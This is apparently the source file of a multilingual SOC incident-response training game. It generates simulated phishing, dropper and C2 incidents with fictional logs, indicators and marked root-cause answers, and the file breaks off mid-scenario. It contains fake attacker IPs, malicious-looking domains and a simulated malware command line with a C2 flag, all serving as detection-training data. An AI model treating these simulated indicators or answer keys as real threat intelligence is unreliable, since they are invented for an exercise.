import type { LocalizedText, Ticket } from '../types';
import type {
  CyberDifficulty,
  CyberScenarioId,
  CyberUrgency,
  EndpointConnection,
  EndpointProcess,
  EventViewerEntry,
  IncidentChainContext,
  IncidentRootCauseOption,
  MalwareFinding,
  ManagedEndpoint,
  ManagedUserAccount,
  PersistenceArtifact,
  SecurityIncidentCase,
  SiemLogEntry,
} from './desktop-types';

export interface EndpointConfigTamper {
  deviceId: string;
  disableFirewall?: boolean;
  disableEdr?: boolean;
  exposePort?: string;
}

export interface IncidentBundle {
  incident: SecurityIncidentCase;
  siemEntries: Omit<SiemLogEntry, 'id' | 'flagged'>[];
  eventEntries: Omit<EventViewerEntry, 'id'>[];
  malware?: Omit<MalwareFinding, 'id'>;
  process?: Omit<EndpointProcess, 'id'>;
  connection?: Omit<EndpointConnection, 'id'>;
  persistence?: Omit<PersistenceArtifact, 'id'>;
  configTamper?: EndpointConfigTamper;
}

export interface ChainSpec {
  chainId: string;
  stage: number;
  total: number;
  nextPreset?: CyberScenarioId;
  context: IncidentChainContext;
}

export interface ScenarioCatalogEntry {
  id: CyberScenarioId;
  difficulty: CyberDifficulty;
  label: LocalizedText;
}

function L(id: string, en: string, ja: string, zh: string): LocalizedText {
  return { id, en, ja, zh };
}

export const SCENARIO_CATALOG: ScenarioCatalogEntry[] = [
  { id: 'phishing_cred', difficulty: 'L1', label: L('Phishing & Pencurian Kredensial', 'Phishing & Credential Theft', 'フィッシング＆認証情報窃取', '钓鱼邮件与凭据窃取') },
  { id: 'bec_wire_fraud', difficulty: 'L2', label: L('Business Email Compromise (BEC)', 'Business Email Compromise (BEC)', 'ビジネスメール詐欺 (BEC)', '商业邮件欺诈 (BEC)') },
  { id: 'bruteforce_rdp', difficulty: 'L1', label: L('Brute-Force Login RDP', 'RDP Brute-Force Login', 'RDP総当たり攻撃', 'RDP 暴力破解登录') },
  { id: 'password_spraying', difficulty: 'L2', label: L('Password Spraying Lintas Akun', 'Multi-Account Password Spraying', 'パスワードスプレー攻撃', '跨账号密码喷洒攻击') },
  { id: 'account_takeover', difficulty: 'L2', label: L('Account Takeover (Pembajakan Sesi)', 'Account Takeover (Session Hijack)', 'アカウント乗っ取り (ATO)', '账号接管 (会话劫持)') },
  { id: 'suspicious_login', difficulty: 'L1', label: L('Login Mencurigakan / Lokasi Anomali', 'Suspicious Login / Unusual Location', '不審なログイン・異常ロケーション', '异地/异常设备登录') },
  { id: 'malware_invoice', difficulty: 'L1', label: L('Deteksi Malware & Dropper', 'Malware Dropper & PowerShell C2', 'マルウェア検出＆ドロッパー', '恶意软件投放与 C2') },
  { id: 'powershell_obfuscated', difficulty: 'L2', label: L('Aktivitas PowerShell Terenkripsi', 'Suspicious Obfuscated PowerShell', '難読化PowerShell実行検知', '可疑混淆 PowerShell 活动') },
  { id: 'ransomware_sim', difficulty: 'L3', label: L('Simulasi Ransomware & Enkripsi', 'Ransomware Encryption Activity', 'ランサムウェア暗号化検知', '勒索软件加密告警') },
  { id: 'privilege_escalation', difficulty: 'L2', label: L('Privilege Escalation & Abuse', 'Privilege Escalation & Access Abuse', '権限昇格・アクセス悪用', '权限提升与越权滥用') },
  { id: 'insider_threat', difficulty: 'L2', label: L('Insider Threat & Akses Internal', 'Insider Threat & Bulk Access', '内部脅威・機密一括アクセス', '内部威胁与异常访问') },
  { id: 'c2_exfil_hr', difficulty: 'L2', label: L('Eksfiltrasi Data Sensitif', 'Sensitive Data Exfiltration', '機密データ外部持ち出し', '敏感数据外泄') },
  { id: 'rogue_device', difficulty: 'L2', label: L('Rogue Device di Jaringan Kantor', 'Rogue Device on Corporate LAN', '社内LAN不正接続端末', '办公网非法接入设备') },
  { id: 'arp_spoofing', difficulty: 'L2', label: L('ARP Spoofing & Gangguan MITM', 'ARP Spoofing & MITM Disruption', 'ARPスプーフィング・MITM', 'ARP 欺骗与中间人干扰') },
  { id: 'dns_hijacking', difficulty: 'L2', label: L('DNS Anomaly / Hijacking Berbahaya', 'DNS Anomaly & Malicious Hijacking', 'DNS異常・ハイジャック検知', 'DNS 异常与恶意劫持') },
  { id: 'port_scanning', difficulty: 'L1', label: L('Port Scanning & Reconnaissance', 'Port Scanning & Reconnaissance', 'ポートスキャン・偵察活動', '端口扫描与网络侦察') },
  { id: 'ddos_sim', difficulty: 'L3', label: L('Simulasi DDoS & Outbound Flood', 'DDoS & Suspicious Traffic Flood', '社内サービスDDoS攻撃', '办公服务 DDoS 与异常流量') },
  { id: 'webapp_attack', difficulty: 'L2', label: L('Serangan Web App (SQLi / Webshell)', 'Web App Attack (SQLi / Webshell)', 'Webアプリ攻撃 (SQLi/Webshell)', 'Web 应用攻击 (SQLi/Webshell)') },
  { id: 'sec_misconfig', difficulty: 'L1', label: L('Salah Konfigurasi Firewall / EDR', 'Firewall / EDR Misconfiguration', 'FW/EDR 構成不備・設定ドリフト', '防火墙 / EDR 安全配置错误') },
  { id: 'lateral_erp', difficulty: 'L3', label: L('Lateral Movement & Server Internal', 'Lateral Movement & Internal Servers', '横展開・社内サーバー攻撃', '横向移动与内网服务器攻击') },
  { id: 'unauth_remote_access', difficulty: 'L2', label: L('Unauthorized Remote Access (RMM)', 'Unauthorized Remote Access (RMM)', '無許可リモートアクセスツール', '未授权远程控制工具 (RMM)') },
  { id: 'vpn_compromise', difficulty: 'L3', label: L('Kompromi VPN & Pemindaian Subnet', 'VPN Compromise & Subnet Scan', 'VPN侵害・社内スキャン検知', 'VPN 沦陷与内网扫描') },
  { id: 'suspicious_usb', difficulty: 'L1', label: L('Penggunaan USB Tidak Sah', 'Unauthorized USB Usage', '無許可USBデバイス接続', '未授权 USB 设备接入') },
  { id: 'shadow_it_saas', difficulty: 'L1', label: L('Shadow IT & Cloud Sync Ilegal', 'Shadow IT & Unapproved SaaS Sync', 'シャドーIT・無許可クラウド同期', '影子 IT 与未授权云同步') },
  { id: 'cloud_storage_misconfig', difficulty: 'L2', label: L('Misconfigured Cloud Storage & Leak', 'Misconfigured Cloud Storage & Data Leak', 'クラウド設定不備・データ漏洩', '云存储配置错误与数据泄露') },
  { id: 'malware_persistence', difficulty: 'L3', label: L('Persistence & Scheduled Task Abuse', 'Persistence & Scheduled Task Abuse', '永続化・タスクスケジューラ悪用', '持久化与计划任务滥用') },
  { id: 'false_positive', difficulty: 'L2', label: L('False Positive Sistem Keamanan', 'Security Alert False Positive', 'セキュリティ誤検知 (False Positive)', '安全系统误报核查') },
];

export const ALL_DYNAMIC_SCENARIOS: CyberScenarioId[] = SCENARIO_CATALOG.map((s) => s.id);

export const INCIDENT_CHAIN_TEMPLATES: Array<{
  name: LocalizedText;
  stages: [CyberScenarioId, CyberScenarioId, CyberScenarioId];
}> = [
  {
    name: L('Rantai Phishing -> Persistensi -> File Server', 'Phishing -> Persistence -> File Server Chain', 'フィッシング→永続化→ファイルサーバー連鎖', '钓鱼→持久化→文件服务器攻击链'),
    stages: ['phishing_cred', 'malware_persistence', 'lateral_erp'],
  },
  {
    name: L('Rantai USB -> Privilege Escalation -> Ransomware', 'USB -> Privilege Escalation -> Ransomware Chain', 'USB→権限昇格→ランサムウェア連鎖', 'USB→提权→勒索软件攻击链'),
    stages: ['suspicious_usb', 'privilege_escalation', 'ransomware_sim'],
  },
  {
    name: L('Rantai Port Scan -> Brute-Force -> Eksfiltrasi', 'Port Scan -> Brute-Force -> Exfiltration Chain', 'ポートスキャン→総当たり→持ち出し連鎖', '端口扫描→暴力破解→数据外泄链'),
    stages: ['port_scanning', 'bruteforce_rdp', 'c2_exfil_hr'],
  },
  {
    name: L('Rantai Password Spray -> Account Takeover -> BEC', 'Password Spray -> Account Takeover -> BEC Chain', 'パスワードスプレー→乗っ取り→BEC連鎖', '密码喷洒→账号接管→BEC欺诈链'),
    stages: ['password_spraying', 'account_takeover', 'bec_wire_fraud'],
  },
  {
    name: L('Rantai VPN Compromise -> PowerShell -> Lateral ERP', 'VPN Compromise -> PowerShell -> Lateral ERP Chain', 'VPN侵害→PowerShell→横展開連鎖', 'VPN沦陷→PowerShell→横向移动链'),
    stages: ['vpn_compromise', 'powershell_obfuscated', 'lateral_erp'],
  },
];

const EXTERNAL_ATTACKER_IPS = [
  { ip: '198.51.100.92', geo: 'Frankfurt / AS205100' },
  { ip: '203.0.113.77', geo: 'Amsterdam / AS49981' },
  { ip: '192.0.2.118', geo: 'Singapore Relay / AS132203' },
  { ip: '198.51.100.44', geo: 'Bucharest / AS9009' },
  { ip: '203.0.113.194', geo: 'Moscow Proxy / AS44050' },
  { ip: '192.0.2.209', geo: 'Sofia Exit / AS60781' },
];

const MALICIOUS_DOMAINS = [
  'hr-payroll-verify.xyz',
  'nusa-sso-login.top',
  'cdn-patch-relay.biz',
  'invoice-portal-id.click',
  'cloud-sync-backup.xyz',
  'erp-auth-mirror.top',
];

function pick<T>(arr: readonly T[]): T {
  return arr[Math.floor(Math.random() * arr.length)];
}

function shuffleOptions(opts: IncidentRootCauseOption[]): IncidentRootCauseOption[] {
  const out = [...opts];
  for (let i = out.length - 1; i > 0; i--) {
    const j = Math.floor(Math.random() * (i + 1));
    [out[i], out[j]] = [out[j], out[i]];
  }
  return out;
}

function offsetOfficeTime(officeTime: string, deltaMinutes: number): string {
  const parts = officeTime.split(':');
  if (parts.length !== 2) return officeTime;
  const h = parseInt(parts[0], 10);
  const m = parseInt(parts[1], 10);
  if (Number.isNaN(h) || Number.isNaN(m)) return officeTime;
  const total = Math.max(480, h * 60 + m + deltaMinutes);
  const nh = Math.floor(total / 60) % 24;
  const nm = total % 60;
  return `${String(nh).padStart(2, '0')}:${String(nm).padStart(2, '0')}`;
}

function makeHexHash(seed: string): string {
  let h = 2166136261;
  for (let i = 0; i < seed.length; i++) {
    h ^= seed.charCodeAt(i);
    h = Math.imul(h, 16777619);
  }
  const seg = (n: number) => ((h ^ (n * 2654435761)) >>> 0).toString(16).padStart(8, '0');
  return `${seg(1)}${seg(2)}${seg(3)}${seg(4)}`;
}

function makePid(seed: number): number {
  return 2400 + ((seed * 317 + Math.floor(Math.random() * 4000)) % 6500);
}

function pickTargetEndpoint(
  endpoints: ManagedEndpoint[],
  users: ManagedUserAccount[],
  busyDeviceIds: Set<string>,
  preferredIds?: string[],
): { ep: ManagedEndpoint; user: ManagedUserAccount } {
  let candidates = endpoints;
  if (preferredIds && preferredIds.length > 0) {
    const pref = endpoints.filter((e) => preferredIds.includes(e.deviceId));
    if (pref.length > 0) candidates = pref;
  }
  const free = candidates.filter((e) => !busyDeviceIds.has(e.deviceId));
  const pool = free.length > 0 ? free : candidates;
  const ep = pick(pool);
  const user =
    users.find((u) => u.deviceId === ep.deviceId) ??
    users[0] ?? {
      id: 'user_default',
      username: ep.ownerName.toLowerCase().replace(/\s+/g, '.'),
      fullName: ep.ownerName,
      department: ep.department,
      role: 'Staff',
      pcHostname: ep.hostname,
      deviceId: ep.deviceId,
      status: 'Active' as const,
      groups: ['GRP_CORP_ALL'],
      mfaEnabled: true,
      lastLogin: '08:05',
    };
  return { ep, user };
}

export function pickNextDynamicScenario(recent: CyberScenarioId[]): CyberScenarioId {
  const fresh = ALL_DYNAMIC_SCENARIOS.filter((s) => !recent.includes(s));
  const pool = fresh.length > 0 ? fresh : ALL_DYNAMIC_SCENARIOS;
  return pick(pool);
}

export function buildSecurityIncidentBundle(
  preset: CyberScenarioId,
  code: string,
  officeTime: string,
  endpoints: ManagedEndpoint[],
  users: ManagedUserAccount[] = [],
  linkedTicket?: Ticket,
  busyDeviceIds: Set<string> = new Set(),
  chain?: ChainSpec,
): IncidentBundle {
  const tMinus4 = offsetOfficeTime(officeTime, -4);
  const tMinus2 = offsetOfficeTime(officeTime, -2);
  const attackerPick = pick(EXTERNAL_ATTACKER_IPS);
  const extIp = chain?.context.attackerIp ?? attackerPick.ip;
  const extGeo = attackerPick.geo;
  const extDomain = chain?.context.attackerDomain ?? pick(MALICIOUS_DOMAINS);
  const sha = makeHexHash(`${code}-${preset}-${officeTime}`);
  const pid = makePid(code.length * 13 + preset.length * 7);

  const catEntry = SCENARIO_CATALOG.find((c) => c.id === preset);
  const categoryLabel =
    catEntry?.label ??
    L('Insiden Keamanan SOC', 'SOC Security Incident', 'SOCセキュリティインシデント', 'SOC 安全事件');

  const baseCase = (partial: {
    title: LocalizedText;
    summary: LocalizedText;
    initialAlert?: LocalizedText;
    earlyIndicators?: LocalizedText[];
    attackStages?: LocalizedText[];
    lateResponseImpact?: LocalizedText;
    recoveryPath?: LocalizedText;
    severity: 'Medium' | 'High' | 'Critical';
    urgency: CyberUrgency;
    difficulty: CyberDifficulty;
    ep: ManagedEndpoint;
    username: string;
    sourceIp: string;
    scopeAssets: string[];
    iocs: string[];
    isFalsePositive?: boolean;
    recommendEscalate?: boolean;
    requiresQuarantine?: boolean;
    requiresIpBlock?: boolean;
    requiresAccountLock?: boolean;
    requiresProcessKill?: boolean;
    requiresIsolate?: boolean;
    requiresPersistenceRemoval?: boolean;
    requiresConfigFix?: boolean;
    requiresDeepScan?: boolean;
    minEvidenceCount?: number;
    rootCauseOptions: IncidentRootCauseOption[];
    timelineFirst: string;
  }): SecurityIncidentCase => {
    const isFp = Boolean(partial.isFalsePositive);
    const spreadInterval = partial.severity === 'Critical' ? 75 : partial.severity === 'High' ? 95 : 120;
    const defaultInitialAlert = L(
      `Sensor SIEM/EDR memicu alert ${partial.severity} pada ${partial.ep.hostname} (${partial.username}) dari ${partial.sourceIp}. Periksa log untuk memvalidasi ancaman.`,
      `SIEM/EDR sensor raised a ${partial.severity} alert on ${partial.ep.hostname} (${partial.username}) involving ${partial.sourceIp}. Inspect logs to validate before acting.`,
      `SIEM/EDRが ${partial.ep.hostname} (${partial.username}) にて ${partial.severity} アラートを検知。対応前にログを精査してください。`,
      `SIEM/EDR 在 ${partial.ep.hostname} (${partial.username}) 触发 ${partial.severity} 警报（来源 ${partial.sourceIp}）。请先核查日志再处置。`,
    );
    const defaultEarlyIndicators: LocalizedText[] = [
      L(
        `Endpoint terlibat: ${partial.ep.hostname} (${partial.ep.ip}) • Akun: ${partial.username}`,
        `Involved endpoint: ${partial.ep.hostname} (${partial.ep.ip}) • Account: ${partial.username}`,
        `関連端末: ${partial.ep.hostname} (${partial.ep.ip}) • アカウント: ${partial.username}`,
        `涉及终端：${partial.ep.hostname} (${partial.ep.ip}) • 账号：${partial.username}`,
      ),
      L(
        `Indikator jaringan/proses awal: ${partial.iocs.slice(0, 3).join(' • ')}`,
        `Early network/process indicators: ${partial.iocs.slice(0, 3).join(' • ')}`,
        `初期ネットワーク/プロセス指標: ${partial.iocs.slice(0, 3).join(' • ')}`,
        `早期网络/进程指标：${partial.iocs.slice(0, 3).join(' • ')}`,
      ),
      L(
        isFp
          ? 'Catatan: Beberapa indikator tampak normal untuk jam kerja — bandingkan dengan baseline sebelum isolasi!'
          : 'Korelasikan log SIEM + Event Viewer + koneksi EDR untuk menyusun hipotesis akar masalah.',
        isFp
          ? 'Note: Some indicators overlap with routine IT shift activity — compare against baseline before isolating!'
          : 'Correlate SIEM + Event Viewer + EDR connections to confirm scope and root cause.',
        isFp
          ? '注意：正規業務と重複する指標あり。隔離前にベースラインと比較してください！'
          : 'SIEM・Event Viewer・EDR通信を相関分析して原因と影響範囲を特定してください。',
        isFp
          ? '提示：部分指标可能与正常运维重叠，隔离前请先对比基线！'
          : '请关联 SIEM、事件查看器与 EDR 连接以确认影响范围与根因。',
      ),
    ];
    const defaultStages: LocalizedText[] = isFp
      ? [
          L('Tahap 1: Alert Anomali Masuk', 'Stage 1: Anomaly Alert Fired', '段階1: 異常アラート検知', '阶段 1：触发异常警报'),
          L('Tahap 2: Verifikasi Baseline & Tanda Tangan', 'Stage 2: Baseline & Signature Check', '段階2: ベースライン検証', '阶段 2：基线与签名核验'),
          L('Tahap 3: Tutup False Positive Tanpa Gangguan', 'Stage 3: Dismiss FP Safely', '段階3: 誤検知クローズ', '阶段 3：安全关闭误报'),
        ]
      : [
          L('Tahap 1: Deteksi Awal / Akses Awal', 'Stage 1: Initial Alert / Access', '段階1: 初期検知・侵入', '阶段 1：初始告警/入侵'),
          L('Tahap 2: Eskalasi & Pengumpulan Kredensial', 'Stage 2: Escalation & Discovery', '段階2: 権限拡大・探索', '阶段 2：提权与内网探测'),
          L('Tahap 3: Penyebaran Lateral & Dampak Divisi', 'Stage 3: Lateral Spread & Impact', '段階3: 横展開・部署影響', '阶段 3：横向扩散与业务影响'),
        ];
    const defaultLateImpact = isFp
      ? L(
          'Tidak ada penyebaran serangan, namun isolasi tergesa-gesa akan mengganggu produktivitas divisi.',
          'No active attack spread, but premature isolation will disrupt department productivity.',
          '攻撃拡大はありませんが、誤隔離すると部署業務が停止します。',
          '无真实攻击扩散，但仓促隔离将导致部门业务中断。',
        )
      : L(
          `Jika terlambat diisolasi/diblokir, ancaman akan menyebar lateral ke endpoint divisi lain dan meningkatkan risiko kebocoran data.`,
          `If containment is delayed, the threat will spread laterally to adjacent department endpoints and escalate business impact.`,
          `封じ込めが遅れると他端末へ横展開し、データ漏洩や業務停止に拡大します。`,
          `若延迟遏制，威胁将横向扩散至相邻部门主机并扩大业务损失。`,
        );
    const defaultRecovery = isFp
      ? L(
          'Kumpulkan bukti log -> Verifikasi aktivitas sah -> Pilih Root Cause False Positive -> Tutup sebagai False Positive.',
          'Collect log evidence -> Confirm benign baseline -> Verify False Positive root cause -> Dismiss as False Positive.',
          '証拠収集→正規活動確認→誤検知原因選択→誤検知としてクローズ。',
          '收集日志证据 → 核实正常基线 → 选择误报根因 → 按误报关闭。',
        )
      : L(
          '1) Kumpulkan bukti SIEM/EV -> 2) Containment (Blokir IP/Kunci Akun/Isolasi) -> 3) Eradication (Karantina/Hapus Persistensi) -> 4) Deep Scan & Laporan.',
          '1) Collect SIEM/EV evidence -> 2) Contain (Block IP/Lock Account/Isolate) -> 3) Eradicate (Quarantine/Remove Persistence) -> 4) Deep Scan & Report.',
          '1) 証拠収集 → 2) 封じ込め(遮断/ロック/隔離) → 3) 根絶(隔離/永続化削除) → 4) 復旧検証＆報告。',
          '1) 收集 SIEM/EV 证据 → 2) 遏制(封禁/锁号/隔离) → 3) 根除(查杀/清持久化) → 4) 深度扫描与报告。',
        );

    return {
      id: code,
      code,
      preset,
      categoryLabel,
      title: partial.title,
      summary: partial.summary,
      initialAlert: partial.initialAlert ?? defaultInitialAlert,
      earlyIndicators: partial.earlyIndicators ?? defaultEarlyIndicators,
      attackStages: partial.attackStages ?? defaultStages,
      currentStageIndex: 0,
      spreadTimerSec: isFp ? 0 : spreadInterval,
      spreadIntervalSec: spreadInterval,
      spreadCount: 0,
      spreadHosts: [],
      lateResponseImpact: partial.lateResponseImpact ?? defaultLateImpact,
      recoveryPath: partial.recoveryPath ?? defaultRecovery,
      assessedSeverity: null,
      reinfectedCount: 0,
      postIncidentReport: '',
      severity: partial.severity,
      urgency: partial.urgency,
      difficulty: partial.difficulty,
      targetDeviceId: partial.ep.deviceId,
      affectedHost: partial.ep.hostname,
      affectedUser: partial.username,
      sourceIp: partial.sourceIp,
      scopeAssets: partial.scopeAssets,
      iocs: partial.iocs,
      openedAt: officeTime,
      linkedTicketId: linkedTicket?.id,
      status: 'Open',
      isFalsePositive: isFp,
      recommendEscalate: Boolean(partial.recommendEscalate),
      requiresQuarantine: Boolean(partial.requiresQuarantine),
      requiresIpBlock: Boolean(partial.requiresIpBlock),
      requiresAccountLock: Boolean(partial.requiresAccountLock),
      requiresProcessKill: Boolean(partial.requiresProcessKill),
      requiresIsolate: partial.requiresIsolate ?? !isFp,
      requiresPersistenceRemoval: Boolean(partial.requiresPersistenceRemoval),
      requiresConfigFix: Boolean(partial.requiresConfigFix),
      requiresDeepScan: Boolean(partial.requiresDeepScan),
      recoveryValidated: false,
      minEvidenceCount: partial.minEvidenceCount ?? 2,
      chainId: chain?.chainId,
      chainStage: chain?.stage,
      chainTotal: chain?.total,
      nextChainPreset: chain?.nextPreset,
      chainContext: chain?.context,
      rootCauseOptions: shuffleOptions(partial.rootCauseOptions),
      selectedRootCauseId: null,
      rootCauseVerified: false,
      mistakesCount: 0,
      steps: {
        investigated: false,
        evidenceCollected: false,
        hostIdentified: false,
        endpointIsolated: false,
        remediated: false,
        documented: false,
      },
      evidenceIds: [],
      timeline: [{ time: officeTime, text: partial.timelineFirst }],
      resolutionNote: '',
    };
  };

  // ---------------------------------------------------------------------------
  // 0. TICKET-LINKED SECURITY INCIDENT
  // ---------------------------------------------------------------------------
  if (preset === 'ticket_linked' && linkedTicket) {
    const ep = endpoints.find((e) => e.deviceId === linkedTicket.targetDeviceId) ?? endpoints[5];
    const userHandle =
      users.find((u) => u.deviceId === ep.deviceId)?.username ??
      ep.ownerName.toLowerCase().replace(/\s+/g, '.');
    return {
      incident: baseCase({
        title: linkedTicket.title,
        summary: linkedTicket.description,
        severity: 'Critical',
        urgency: 'Critical',
        difficulty: 'L2',
        ep,
        username: userHandle,
        sourceIp: extIp,
        scopeAssets: [ep.hostname, userHandle, `Ticket ${linkedTicket.id}`],
        iocs: [extIp, 'Lampiran_Faktur.exe', `SHA256:${sha.slice(0, 12)}...`, 'EVT-7045'],
        requiresQuarantine: true,
        requiresIpBlock: true,
        requiresProcessKill: true,
        requiresIsolate: true,
        rootCauseOptions: [
          {
            id: 'rc_correct',
            label: L(
              `Lampiran trojan mengeksekusi dropper unsigned & membuka beacon keluar ke ${extIp}.`,
              `Trojan attachment executed an unsigned dropper & opened outbound beacon to ${extIp}.`,
              `トロイの木馬添付ファイルが未署名ドロッパーを実行し ${extIp} へ通信。`,
              `木马附件执行未签名投放器并向 ${extIp} 建立外连信标。`,
            ),
            correct: true,
          },
          {
            id: 'rc_wrong1',
            label: L(
              'False positive dari pembaruan otomatis NusaOffice Suite.',
              'False positive caused by automatic NusaOffice Suite update.',
              'NusaOffice自動更新による誤検知。',
              'NusaOffice 自动更新导致的误报。',
            ),
            correct: false,
          },
          {
            id: 'rc_wrong2',
            label: L(
              'Kerusakan fisik kabel LAN Cat6 pada switch port.',
              'Physical Cat6 LAN cable fault on switch port.',
              'スイッチポートのLANケーブル物理障害。',
              '交换机端口 Cat6 网线物理损坏。',
            ),
            correct: false,
          },
        ],
        timelineFirst: `[SOC] ${code} opened from ServiceDesk ticket ${linkedTicket.id} on ${ep.hostname}.`,
      }),
      siemEntries: [
        {
          timestamp: tMinus2,
          eventId: 'EVT-7045',
          category: 'malware',
          severity: 'Critical',
          sourceIp: extIp,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: userHandle,
          summary: linkedTicket.title,
          incidentId: code,
        },
        {
          timestamp: officeTime,
          eventId: 'EVT-5156',
          category: 'network',
          severity: 'High',
          sourceIp: extIp,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: userHandle,
          summary: L(
            `Koneksi C2 keluar terdeteksi dari ${ep.hostname} ke ${extIp}:8443.`,
            `Outbound C2 connection detected from ${ep.hostname} to ${extIp}:8443.`,
            `${ep.hostname} から ${extIp}:8443 への不審なC2通信を検出。`,
            `检测到 ${ep.hostname} 向 ${extIp}:8443 发起可疑 C2 外连。`,
          ),
          incidentId: code,
        },
      ],
      eventEntries: [
        {
          timestamp: officeTime,
          channel: 'Security',
          level: 'Critical',
          eventId: '4688',
          source: 'Security-Auditing',
          host: ep.hostname,
          deviceId: ep.deviceId,
          user: userHandle,
          sourceIp: extIp,
          processName: 'Lampiran_Faktur.exe',
          pid,
          sha256: sha,
          summary: L(
            'Proses baru unsigned Lampiran_Faktur.exe dijalankan dari folder Downloads.',
            'New unsigned process Lampiran_Faktur.exe spawned from Downloads folder.',
            'Downloadsから未署名プロセス Lampiran_Faktur.exe が起動。',
            '下载目录中启动了未签名进程 Lampiran_Faktur.exe。',
          ),
          detail: L(
            `PID: ${pid} | Parent: outlook.exe | SHA-256: ${sha} | Remote C2: ${extIp}:8443`,
            `PID: ${pid} | Parent: outlook.exe | SHA-256: ${sha} | Remote C2: ${extIp}:8443`,
            `PID: ${pid} | 親プロセス: outlook.exe | SHA-256: ${sha} | 宛先: ${extIp}:8443`,
            `PID: ${pid} | 父进程: outlook.exe | SHA-256: ${sha} | 远端 C2: ${extIp}:8443`,
          ),
          suspicious: true,
          collectedAsEvidence: false,
          incidentId: code,
        },
      ],
      malware: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        threatName: 'Trojan.NusaDropper.Gen',
        filePath: `C:\\Users\\${ep.ownerName.replace(/\s+/g, '')}\\Downloads\\Lampiran_Faktur.exe`,
        sha256: sha,
        severity: 'Critical',
        detectedAt: officeTime,
        status: 'Active',
        incidentId: code,
      },
      process: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        pid,
        name: 'Lampiran_Faktur.exe',
        user: userHandle,
        cpuPct: 38,
        memMb: 184,
        commandLine: `Lampiran_Faktur.exe --persist --c2 ${extIp}`,
        signed: false,
        suspicious: true,
        status: 'Running',
        incidentId: code,
      },
      connection: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        processName: 'Lampiran_Faktur.exe',
        localPort: 54920,
        remoteIp: extIp,
        remotePort: 8443,
        domain: extDomain,
        protocol: 'HTTPS',
        bytesOutKb: 640,
        suspicious: true,
        status: 'Active',
        incidentId: code,
      },
    };
  }

  // ---------------------------------------------------------------------------
  // 1. PHISHING EMAIL & CREDENTIAL THEFT
  // ---------------------------------------------------------------------------
  if (preset === 'phishing_cred') {
    const { ep, user } = pickTargetEndpoint(endpoints, users, busyDeviceIds);
    return {
      incident: baseCase({
        title: L(
          `Email Phishing & Pencurian Kredensial SSO (${user.username} di ${ep.hostname})`,
          `Phishing Email & SSO Credential Theft (${user.username} on ${ep.hostname})`,
          `フィッシングメール＆SSO認証情報窃取 (${user.username} / ${ep.hostname})`,
          `钓鱼邮件与 SSO 凭据窃取 (${user.username} @ ${ep.hostname})`,
        ),
        summary: L(
          `${user.fullName} mengklik tautan "Verifikasi Password HR" menuju ${extDomain} (${extIp}). Dua menit kemudian sesi SSO baru muncul dari IP eksternal tersebut. Kumpulkan bukti, blokir IP phishing, dan kunci akun ${user.username}!`,
          `${user.fullName} clicked a fake "HR Password Verify" link to ${extDomain} (${extIp}). Two minutes later an external SSO login succeeded from that IP. Collect evidence, block the phishing IP, and lock ${user.username}!`,
          `${user.fullName}が偽リンク(${extDomain})をクリック後、${extIp}から不正なSSOログインが発生。証拠収集・IP遮断・アカウントロックを実行。`,
          `${user.fullName} 点击了指向 ${extDomain} (${extIp}) 的仿冒链接，随后外部 IP 成功登录其 SSO 账号。请收集证据、封禁钓鱼 IP 并锁定 ${user.username}！`,
        ),
        severity: 'High',
        urgency: 'High',
        difficulty: 'L1',
        ep,
        username: user.username,
        sourceIp: extIp,
        scopeAssets: [ep.hostname, user.username, 'NusaSSO Portal'],
        iocs: [extIp, extDomain, user.username, 'EVT-5156', 'EVT-4624'],
        requiresIpBlock: true,
        requiresAccountLock: true,
        requiresIsolate: false,
        rootCauseOptions: [
          {
            id: 'rc_phish_ok',
            label: L(
              `Kredensial ${user.username} dicuri melalui situs phishing ${extDomain} (${extIp}) lalu dipakai login SSO eksternal.`,
              `${user.username} credentials were harvested via phishing site ${extDomain} (${extIp}) and reused for external SSO logon.`,
              `フィッシングサイト ${extDomain} で ${user.username} の認証情報が窃取され外部ログインに悪用された。`,
              `${user.username} 的凭据被钓鱼网站 ${extDomain} (${extIp}) 窃取并用于外部 SSO 登录。`,
            ),
            correct: true,
          },
          {
            id: 'rc_phish_w1',
            label: L(
              'Sertifikat SSL portal HR internal kadaluarsa sehingga browser menampilkan peringatan.',
              'Internal HR portal SSL certificate expired causing a browser warning.',
              '社内HRポータルのSSL証明書期限切れ。',
              '内部人事门户 SSL 证书过期引发浏览器告警。',
            ),
            correct: false,
          },
          {
            id: 'rc_phish_w2',
            label: L(
              'False positive dari sesi login VPN kantor yang sah.',
              'False positive from a legitimate corporate VPN sign-in.',
              '正規の社内VPN接続による誤検知。',
              '合法公司 VPN 登录引发的误报。',
            ),
            correct: false,
          },
        ],
        timelineFirst: `[SIEM] Phishing click (${extDomain}) followed by anomalous SSO logon for ${user.username}.`,
      }),
      siemEntries: [
        {
          timestamp: tMinus2,
          eventId: 'EVT-5156',
          category: 'network',
          severity: 'High',
          sourceIp: extIp,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            `Form POST kredensial dikirim dari browser ${ep.hostname} ke domain phishing ${extDomain}.`,
            `Credential POST submitted from ${ep.hostname} browser to phishing domain ${extDomain}.`,
            `${ep.hostname} のブラウザからフィッシングサイト ${extDomain} へ認証情報POSTを検出。`,
            `${ep.hostname} 浏览器向钓鱼域名 ${extDomain} 提交了账号凭据 POST 请求。`,
          ),
          incidentId: code,
        },
        {
          timestamp: officeTime,
          eventId: 'EVT-4624',
          category: 'auth',
          severity: 'Critical',
          sourceIp: extIp,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            `Login SSO berhasil untuk ${user.username} dari IP eksternal ${extIp} (${extGeo}) tanpa perangkat terkelola.`,
            `SSO sign-in succeeded for ${user.username} from external IP ${extIp} (${extGeo}) on unmanaged device.`,
            `未管理端末・外部IP ${extIp} から ${user.username} のSSOログイン成功を検出。`,
            `未受管设备从外部 IP ${extIp} (${extGeo}) 成功登录 ${user.username} 的 SSO 账号。`,
          ),
          incidentId: code,
        },
      ],
      eventEntries: [
        {
          timestamp: tMinus2,
          channel: 'Application',
          level: 'Warning',
          eventId: '4100',
          source: 'NusaMail-PhishGuard',
          host: ep.hostname,
          deviceId: ep.deviceId,
          user: user.username,
          sourceIp: extIp,
          summary: L(
            `Email eksternal spoofing "hr-admin@nusantara-verify.xyz" diklik oleh ${user.username}.`,
